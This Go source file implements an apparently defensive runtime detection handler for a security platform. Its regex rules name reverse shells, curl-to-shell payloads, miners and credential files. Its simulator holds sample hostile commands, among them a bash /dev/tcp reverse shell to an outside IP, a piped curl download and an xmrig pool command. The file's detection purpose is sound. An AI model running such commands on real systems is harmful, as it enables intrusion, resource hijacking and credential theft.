package handler

import (
	"context"
	"fmt"
	"net/http"
	"regexp"

	"github.com/deepfence/ThreatMapper/deepfence_utils/directory"
	"github.com/deepfence/ThreatMapper/deepfence_utils/log"
	httpext "github.com/go-playground/pkg/v5/net/http"
	"github.com/neo4j/neo4j-go-driver/v5/neo4j"
)

// Cloud Detection & Response (CDR) — the runtime detection pipeline: ingest
// runtime telemetry (process / network / file events from a sensor), run a
// behavioral detection engine (MITRE-style techniques), raise RuntimeAlert
// nodes, and drive a response workflow. Network events are correlated against
// the malware-IOC feed for C2 detection. eBPF sensor collection itself is out
// of scope here; events arrive via the ingest API (or the built-in simulator).

// RuntimeEvent is one unit of runtime telemetry.
type RuntimeEvent struct {
	Type     string `json:"type"` // process | network | file
	Host     string `json:"host"`
	Process  string `json:"process"`
	Cmdline  string `json:"cmdline"`
	RemoteIP string `json:"remote_ip"`
	FilePath string `json:"file_path"`
}

type rtRule struct {
	title, severity, technique string
	re                         *regexp.Regexp
}

// behavioral detection rules (RE2-safe — no lookahead).
var rtProcessRules = []rtRule{
	{"Reverse shell execution", "critical", "Execution (T1059)",
		regexp.MustCompile(`(?i)(bash|sh)\s+-i|nc\s+.*\s-e|/dev/tcp/|mkfifo.*\|.*nc|python.*pty\.spawn`)},
	{"Cryptominer activity", "high", "Impact: Resource Hijacking (T1496)",
		regexp.MustCompile(`(?i)(xmrig|minerd|cryptonight|stratum\+tcp|--donate-level)`)},
	{"Remote payload execution", "high", "Ingress Tool Transfer (T1105)",
		regexp.MustCompile(`(?i)(curl|wget)\s+\S+\s*\|\s*(sh|bash)`)},
	{"Known-malicious process", "critical", "Execution (T1059)",
		regexp.MustCompile(`(?i)(kinsing|kdevtmpfsi|masscan|\bmimikatz\b|/tmp/\.[a-z0-9]+)`)},
	{"Privilege escalation attempt", "high", "Privilege Escalation (T1548)",
		regexp.MustCompile(`(?i)(chmod\s+\+s|setuid|sudo\s+su\b|pkexec)`)},
}
var rtFileRules = []rtRule{
	{"Sensitive credential file access", "high", "Credential Access (T1003)",
		regexp.MustCompile(`(?i)(/etc/shadow|id_rsa|\.ssh/|\.aws/credentials|/etc/sudoers)`)},
	{"Possible webshell drop", "critical", "Persistence (T1505)",
		regexp.MustCompile(`(?i)\.(php|jsp|aspx)$`)},
}

type rtDetection struct {
	title, severity, technique, detail string
}

// runtimeDetect evaluates one event against the engine (+ IOC correlation).
func (h *Handler) runtimeDetect(ctx context.Context, session neo4j.SessionWithContext, ev RuntimeEvent) []rtDetection {
	out := []rtDetection{}
	switch ev.Type {
	case "process":
		for _, r := range rtProcessRules {
			if r.re.MatchString(ev.Cmdline) || r.re.MatchString(ev.Process) {
				out = append(out, rtDetection{r.title, r.severity, r.technique, ev.Cmdline})
			}
		}
	case "file":
		for _, r := range rtFileRules {
			if r.re.MatchString(ev.FilePath) {
				out = append(out, rtDetection{r.title, r.severity, r.technique, ev.FilePath})
			}
		}
	case "network":
		if ev.RemoteIP != "" {
			// correlate against the malware-IOC feed (C2 detection).
			rec := readSingle2(ctx, session,
				`MATCH (m:MalwareIOC) WHERE m.value STARTS WITH $ip RETURN m.malware AS malware LIMIT 1`,
				map[string]interface{}{"ip": ev.RemoteIP})
			if rec != nil {
				out = append(out, rtDetection{"C2 communication to known-malicious IP", "critical",
					"Command and Control (T1071)", ev.RemoteIP + " · " + recStr(rec, "malware")})
			}
		}
	}
	return out
}

// readSingle2 is readSingle with params.
func readSingle2(ctx context.Context, session neo4j.SessionWithContext, q string, params map[string]interface{}) *neo4j.Record {
	res, err := session.Run(ctx, q, params)
	if err != nil {
		return nil
	}
	rec, err := res.Single(ctx)
	if err != nil {
		return nil
	}
	return rec
}

// ingestEvents runs detection on a batch and persists alerts. Returns count created.
func (h *Handler) ingestEvents(ctx context.Context, session neo4j.SessionWithContext, events []RuntimeEvent) int {
	created := 0
	for _, ev := range events {
		for _, d := range h.runtimeDetect(ctx, session, ev) {
			id := "rt-" + slugifyPolicy(ev.Host) + "-" + slugifyPolicy(d.title)
			if _, err := session.Run(ctx, `
				MERGE (a:RuntimeAlert{id:$id})
				ON CREATE SET a.created_at=TIMESTAMP(), a.status='open'
				SET a.title=$title, a.severity=$severity, a.technique=$technique,
				    a.host=$host, a.process=$process, a.detail=$detail, a.last_seen=TIMESTAMP()`,
				map[string]interface{}{
					"id": id, "title": d.title, "severity": d.severity, "technique": d.technique,
					"host": ev.Host, "process": ev.Process, "detail": d.detail,
				}); err == nil {
				created++
			}
		}
	}
	return created
}

// RuntimeAlert is one runtime detection for display.
type RuntimeAlert struct {
	ID        string `json:"id"`
	Title     string `json:"title"`
	Severity  string `json:"severity"`
	Technique string `json:"technique"`
	Host      string `json:"host"`
	Process   string `json:"process"`
	Detail    string `json:"detail"`
	Status    string `json:"status"`
	CreatedAt int64  `json:"created_at"`
}

// IngestRuntimeRequest carries a batch of runtime events from a sensor.
type IngestRuntimeRequest struct {
	Events []RuntimeEvent `json:"events"`
}

// IngestRuntime accepts runtime telemetry and runs detection.
func (h *Handler) IngestRuntime(w http.ResponseWriter, r *http.Request) {
	defer r.Body.Close()
	ctx := r.Context()
	var req IngestRuntimeRequest
	if err := httpext.DecodeJSON(r, httpext.NoQueryParams, MaxPostRequestSize, &req); err != nil {
		h.respondError(&BadDecoding{err}, w)
		return
	}
	session, closeFn, err := h.writeSession(ctx)
	if err != nil {
		http.Error(w, "internal error", http.StatusInternalServerError)
		return
	}
	defer closeFn()
	created := h.ingestEvents(ctx, session, req.Events)
	_ = httpext.JSON(w, http.StatusOK, map[string]int{"events": len(req.Events), "alerts_created": created})
}

// SimulateRuntime injects a representative set of malicious runtime events
// through the detection engine (stand-in for a live eBPF sensor).
func (h *Handler) SimulateRuntime(w http.ResponseWriter, r *http.Request) {
	defer r.Body.Close()
	ctx := r.Context()
	session, closeFn, err := h.writeSession(ctx)
	if err != nil {
		http.Error(w, "internal error", http.StatusInternalServerError)
		return
	}
	defer closeFn()
	sample := []RuntimeEvent{
		{Type: "process", Host: "ip-10-0-1-23", Process: "bash", Cmdline: "bash -i >& /dev/tcp/185.220.101.4/4444 0>&1"},
		{Type: "process", Host: "ip-10-0-1-23", Process: "xmrig", Cmdline: "./xmrig --donate-level 1 -o stratum+tcp://pool.minexmr.com:4444"},
		{Type: "process", Host: "ip-10-0-2-77", Process: "sh", Cmdline: "curl http://203.0.113.9/x.sh | sh"},
		{Type: "file", Host: "ip-10-0-2-77", Process: "cat", FilePath: "/etc/shadow"},
		{Type: "process", Host: "web-prod-1", Process: "nginx", Cmdline: "nginx: worker process"},
	}
	created := h.ingestEvents(ctx, session, sample)
	_ = httpext.JSON(w, http.StatusOK, map[string]int{"events": len(sample), "alerts_created": created})
}

// ListRuntimeAlerts returns alerts + counts for the CDR board.
func (h *Handler) ListRuntimeAlerts(w http.ResponseWriter, r *http.Request) {
	defer r.Body.Close()
	ctx := r.Context()
	nc, err := directory.Neo4jClient(ctx)
	if err != nil {
		log.Error().Msg(err.Error())
		http.Error(w, "internal error", http.StatusInternalServerError)
		return
	}
	session := nc.NewSession(ctx, neo4j.SessionConfig{AccessMode: neo4j.AccessModeRead})
	defer session.Close(ctx)

	resp := struct {
		Critical int64          `json:"critical"`
		High     int64          `json:"high"`
		Open     int64          `json:"open"`
		Alerts   []RuntimeAlert `json:"alerts"`
	}{Alerts: []RuntimeAlert{}}

	if rec := readSingle(ctx, session, `MATCH (a:RuntimeAlert)
		RETURN sum(CASE WHEN a.severity='critical' THEN 1 ELSE 0 END) AS crit,
		       sum(CASE WHEN a.severity='high' THEN 1 ELSE 0 END) AS high,
		       sum(CASE WHEN a.status='open' THEN 1 ELSE 0 END) AS open_c`); rec != nil {
		resp.Critical = ovInt(rec, "crit")
		resp.High = ovInt(rec, "high")
		resp.Open = ovInt(rec, "open_c")
	}

	if res, err := session.Run(ctx, `
		MATCH (a:RuntimeAlert)
		RETURN a.id AS id, coalesce(a.title,'') AS title, coalesce(a.severity,'') AS severity,
		       coalesce(a.technique,'') AS technique, coalesce(a.host,'') AS host,
		       coalesce(a.process,'') AS process, coalesce(a.detail,'') AS detail,
		       coalesce(a.status,'open') AS status, coalesce(a.created_at,0) AS created_at
		ORDER BY CASE a.severity WHEN 'critical' THEN 0 WHEN 'high' THEN 1 ELSE 2 END, created_at DESC
		LIMIT 200`, nil); err == nil {
		if recs, _ := res.Collect(ctx); recs != nil {
			for _, rec := range recs {
				resp.Alerts = append(resp.Alerts, RuntimeAlert{
					ID: recStr(rec, "id"), Title: recStr(rec, "title"), Severity: recStr(rec, "severity"),
					Technique: recStr(rec, "technique"), Host: recStr(rec, "host"),
					Process: recStr(rec, "process"), Detail: recStr(rec, "detail"),
					Status: recStr(rec, "status"), CreatedAt: ovInt(rec, "created_at"),
				})
			}
		}
	}
	_ = httpext.JSON(w, http.StatusOK, resp)
}

var rtStatuses = map[string]bool{"open": true, "investigating": true, "contained": true, "resolved": true}

// RespondRuntimeRequest updates an alert's response status.
type RespondRuntimeRequest struct {
	ID     string `json:"id" validate:"required" required:"true"`
	Status string `json:"status" validate:"required" required:"true"`
}

// RespondRuntime drives the runtime response workflow (open→investigating→contained→resolved).
func (h *Handler) RespondRuntime(w http.ResponseWriter, r *http.Request) {
	defer r.Body.Close()
	ctx := r.Context()
	var req RespondRuntimeRequest
	if err := httpext.DecodeJSON(r, httpext.NoQueryParams, MaxPostRequestSize, &req); err != nil {
		h.respondError(&BadDecoding{err}, w)
		return
	}
	if err := h.Validator.Struct(req); err != nil {
		h.respondError(&ValidatorError{err: err}, w)
		return
	}
	if !rtStatuses[req.Status] {
		h.respondError(&BadDecoding{fmt.Errorf("invalid status %q", req.Status)}, w)
		return
	}
	session, closeFn, err := h.writeSession(ctx)
	if err != nil {
		http.Error(w, "internal error", http.StatusInternalServerError)
		return
	}
	defer closeFn()
	if _, err := session.Run(ctx,
		`MATCH (a:RuntimeAlert{id:$id}) SET a.status=$status, a.updated_at=TIMESTAMP()`,
		map[string]interface{}{"id": req.ID, "status": req.Status}); err != nil {
		http.Error(w, "internal error", http.StatusInternalServerError)
		return
	}
	_ = httpext.JSON(w, http.StatusOK, map[string]string{"status": "ok"})
}

// writeSession opens a write session + returns a close func.
func (h *Handler) writeSession(ctx context.Context) (neo4j.SessionWithContext, func(), error) {
	nc, err := directory.Neo4jClient(ctx)
	if err != nil {
		log.Error().Msg(err.Error())
		return nil, nil, err
	}
	s := nc.NewSession(ctx, neo4j.SessionConfig{AccessMode: neo4j.AccessModeWrite})
	return s, func() { s.Close(ctx) }, nil
}
